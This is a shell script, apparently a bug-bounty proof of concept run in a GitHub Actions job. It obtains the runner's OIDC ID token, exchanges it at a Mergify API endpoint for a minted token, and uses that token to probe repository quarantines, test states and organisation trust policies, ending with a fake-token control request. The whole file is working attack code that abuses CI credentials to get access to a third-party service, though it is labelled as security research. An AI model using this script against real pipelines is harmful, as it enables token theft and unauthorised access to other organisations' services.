#!/bin/sh
echo "ABOS-XC repo=$GITHUB_REPOSITORY event=$GITHUB_EVENT_NAME ref=$GITHUB_REF actor=$GITHUB_ACTOR"
printf 'ABOS-XC secret-sha %s len %s\n' "$(printf %s "$CANARY" | sha256sum | cut -c1-64)" "${#CANARY}"
if [ -z "$ACTIONS_ID_TOKEN_REQUEST_URL" ]; then echo "ABOS-XC no-id-token"; exit 0; fi
tok=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=https://api.mergify.com" | sed -n 's/.*"value":"\([^"]*\)".*/\1/p')
echo "ABOS-XC oidc-len=${#tok}"
printf '{"id_token":"%s"}' "$tok" > /tmp/b.json
code=$(curl -s -o /tmp/x -w '%{http_code}' -X POST "https://api.mergify.com/v1/ci/oidc/exchange" -H "Content-Type: application/json" -H "X-Bug-Bounty: HackerOne-abredhat" --data @/tmp/b.json)
echo "ABOS-XC exchange http=$code"
mt=$(sed -n 's/.*"token":"\([^"]*\)".*/\1/p' /tmp/x)
if [ -z "$mt" ]; then echo "ABOS-XC exchange-body=$(head -c 300 /tmp/x)"; exit 0; fi
echo "ABOS-XC minted sha=$(printf %s "$mt" | sha256sum | cut -c1-16) len=${#mt} expires=$(sed -n 's/.*"expires_in":\([0-9]*\).*/\1/p' /tmp/x)"
q=$(curl -s -o /tmp/q -w '%{http_code}' -H "Authorization: Bearer $mt" -H "X-Bug-Bounty: HackerOne-abredhat" "https://api.mergify.com/v1/ci/abredhat1111-lab/repositories/mq-lab5/quarantines")
echo "ABOS-XC quarantines http=$q body=$(head -c 200 /tmp/q)"
t=$(curl -s -o /tmp/t -w '%{http_code}' -H "Authorization: Bearer $mt" -H "X-Bug-Bounty: HackerOne-abredhat" "https://api.mergify.com/v1/ci/abredhat1111-lab/repositories/mq-lab5/test-states")
echo "ABOS-XC test-states http=$t body=$(head -c 200 /tmp/t)"
o=$(curl -s -o /tmp/o2 -w '%{http_code}' -H "Authorization: Bearer $mt" -H "X-Bug-Bounty: HackerOne-abredhat" "https://api.mergify.com/v1/ci/abredhat1111-lab/oidc/trust-policies")
echo "ABOS-XC org-scope http=$o body=$(head -c 160 /tmp/o2)"
c=$(curl -s -o /tmp/c -w '%{http_code}' -H "Authorization: Bearer mqt_abos_not_a_real_token" -H "X-Bug-Bounty: HackerOne-abredhat" "https://api.mergify.com/v1/ci/abredhat1111-lab/repositories/mq-lab5/quarantines")
echo "ABOS-XC control-token http=$c body=$(head -c 140 /tmp/c)"
